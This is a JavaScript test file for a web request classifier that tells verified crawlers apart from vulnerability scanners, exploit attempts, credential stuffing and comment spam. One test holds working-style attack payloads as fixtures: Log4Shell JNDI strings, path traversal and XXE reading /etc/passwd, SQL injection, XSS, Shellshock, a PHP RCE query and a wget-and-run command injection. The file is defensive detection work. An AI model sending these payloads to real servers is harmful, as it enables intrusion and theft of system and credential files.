import { test } from "node:test";
import assert from "node:assert/strict";
import rules from "../rules/rules.json" with { type: "json" };
import ranges from "../rules/verified-ranges.json" with { type: "json" };
import { compileRules, classify } from "../src/classify.js";
import { makeFormMatchers, summarizeForm } from "../src/forms.js";

const compiled = compileRules(rules, ranges);
const m = makeFormMatchers(rules);
const BROWSER = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36";

function run({ method = "GET", path = "/", query = "", ua = BROWSER, headers = [], body = "", contentType = "", ip = "198.51.100.7", asn = 64500 }) {
  const allHeaders = [["user-agent", ua], ...headers];
  if (contentType) allHeaders.push(["content-type", contentType]);
  const form = summarizeForm({ method, path, query, contentType, bodyText: body }, m, 4096);
  return classify({ method, path, query, ua, headers: allHeaders, bodyText: body, ip, asn }, form, compiled);
}

test("every rule pattern compiles as a JavaScript regular expression", () => {
  for (const section of ["userAgents", "probes", "payloads", "headerFingerprints"]) {
    for (const r of rules[section]) assert.doesNotThrow(() => new RegExp(r.pattern, "i"), `${section}: ${r.name || r.tag}`);
  }
  for (const r of rules.userAgents) assert.ok(rules.categories[r.category], `unknown category ${r.category}`);
});

test("Googlebot from a published Google range is verified", () => {
  const r = run({ ua: "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)", ip: ranges.bots.Googlebot.prefixes.find((p) => p.includes(".")).split("/")[0], asn: 15169 });
  assert.equal(r.category, "search_crawler");
  assert.equal(r.botName, "Googlebot");
  assert.equal(r.verification, "verified");
});

test("Googlebot from a random network only claims the name", () => {
  const r = run({ ua: "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)", asn: 64500 });
  assert.equal(r.category, "search_crawler");
  assert.equal(r.verification, "claims");
});

test("a fake Googlebot asking for .env is a vulnerability scanner", () => {
  const r = run({ path: "/.env", ua: "Mozilla/5.0 (compatible; Googlebot/2.1)" });
  assert.equal(r.category, "vulnerability_scanner");
  assert.ok(r.tags.includes("env_file"));
});

test("GPTBot from the OpenAI range is a verified AI crawler", () => {
  const ip = ranges.bots.GPTBot.prefixes[0].split("/")[0].replace(/\.0$/, ".9");
  const r = run({ ua: "Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko; compatible; GPTBot/1.2; +https://openai.com/gptbot)", ip });
  assert.equal(r.category, "ai_crawler");
  assert.equal(r.verification, "verified");
});

test("known user agents land in the right category", () => {
  const cases = [
    ["Mozilla/5.0 (compatible; ClaudeBot/1.0; +claudebot@anthropic.com)", "ai_crawler"],
    ["Mozilla/5.0 (compatible; AhrefsBot/7.0; +http://ahrefs.com/robot/)", "seo_bot"],
    ["Mozilla/5.0+(compatible; UptimeRobot/2.0; http://www.uptimerobot.com/)", "uptime_monitor"],
    ["Mozilla/5.0 (compatible; CensysInspect/1.1; +https://about.censys.io/)", "internet_scanner"],
    ["Mozilla/5.0 zgrab/0.x", "internet_scanner"],
    ["facebookexternalhit/1.1 (+http://www.facebook.com/externalhit_uatext.php)", "link_preview"],
    ["python-requests/2.31.0", "http_client"],
    ["Go-http-client/1.1", "http_client"],
    ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36", "unknown"],
    ["Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)", "vulnerability_scanner"],
  ];
  for (const [ua, cat] of cases) assert.equal(run({ ua }).category, cat, ua);
});

test("robots.txt and favicon requests are not treated as probes", () => {
  const r = run({ path: "/robots.txt", ua: "Mozilla/5.0 (compatible; bingbot/2.0)" });
  assert.equal(r.category, "search_crawler");
  assert.ok(r.tags.includes("robots_txt"));
  assert.equal(run({ path: "/favicon.ico" }).category, "unknown");
});

test("common probes are tagged", () => {
  const cases = [
    ["/.git/config", "git_exposure"],
    ["/wp-login.php", "wordpress"],
    ["/xmlrpc.php", "wordpress"],
    ["/phpmyadmin/index.php", "phpmyadmin"],
    ["/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "phpunit_rce"],
    ["/actuator/env", "spring_actuator"],
    ["/.aws/credentials", "cloud_credentials"],
    ["/remote/fgt_lang", "vpn_appliance"],
    ["/boaform/admin/formLogin", "iot_router"],
    ["/backup.zip", "config_leak"],
    ["/.env.production", "env_file"],
    ["/api/.env", "env_file"],
    ["/zzcanary-5da26a63.env", "env_file"],
    ["/terraform.tfstate", "config_leak"],
    ["/server.key", "config_leak"],
    ["/secrets.json", "config_leak"],
    ["/config.xml", "config_leak"],
    ["/config.php", "config_leak"],
  ];
  for (const [path, tag] of cases) {
    const r = run({ path, ua: "Mozilla/5.0" });
    assert.ok(r.tags.includes(tag), `${path} should have ${tag}, got ${r.tags}`);
    assert.equal(r.category, "vulnerability_scanner", path);
  }
});

test("exploit payloads are detected in paths, queries, headers and bodies", () => {
  const cases = [
    [{ ua: "${jndi:ldap://203.0.113.9:1389/a}" }, "log4shell"],
    [{ headers: [["x-api-version", "${${lower:j}ndi:rmi://x/y}"]] }, "log4shell"],
    [{ path: "/cgi-bin/.%2e/.%2e/.%2e/etc/passwd" }, "path_traversal"],
    [{ path: "/index.php", query: "id=1%27%20OR%20%271%27%3D%271" }, "sqli"],
    [{ path: "/search", query: "q=%3Cscript%3Ealert(1)%3C/script%3E" }, "xss"],
    [{ path: "/shell", query: "cd+/tmp;wget+http://198.51.100.1/x.sh;sh+x.sh" }, "command_injection"],
    [{ ua: "() { :; }; /bin/bash -c 'id'" }, "shellshock"],
    [{ path: "/index.php", query: "s=/index/think/app/invokefunction&function=call_user_func_array&vars[0]=system" }, "php_rce"],
    [{ method: "POST", path: "/api", contentType: "application/xml", body: '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>' }, "xxe"],
  ];
  for (const [req, tag] of cases) {
    const r = run(req);
    assert.ok(r.tags.includes(tag), `${JSON.stringify(req)} should have ${tag}, got ${r.tags}`);
    assert.equal(r.category, "exploit_attempt");
  }
});

test("ordinary query strings do not look like attacks", () => {
  for (const query of ["a=1&id=5&cat=2", "page=2&sort=asc", "utm_source=news&utm_medium=email", "q=hello+world", "redirect_to=%2Fwp-admin%2F&reauth=1"]) {
    const r = run({ path: "/", query });
    assert.equal(r.category, "unknown", query);
  }
});

test("login form posts are credential stuffing", () => {
  const r = run({ method: "POST", path: "/wp-login.php", contentType: "application/x-www-form-urlencoded", body: "log=admin&pwd=hunter2&wp-submit=Log+In" });
  assert.equal(r.category, "credential_stuffer");
});

test("comments with links are spam", () => {
  const r = run({ method: "POST", path: "/wp-comments-post.php", contentType: "application/x-www-form-urlencoded", body: "comment=Great+post+https%3A%2F%2Fspam.example%2F+https%3A%2F%2Fmore.example&author=Bob&email=bob%40example.com" });
  assert.equal(r.category, "spam_bot");
});
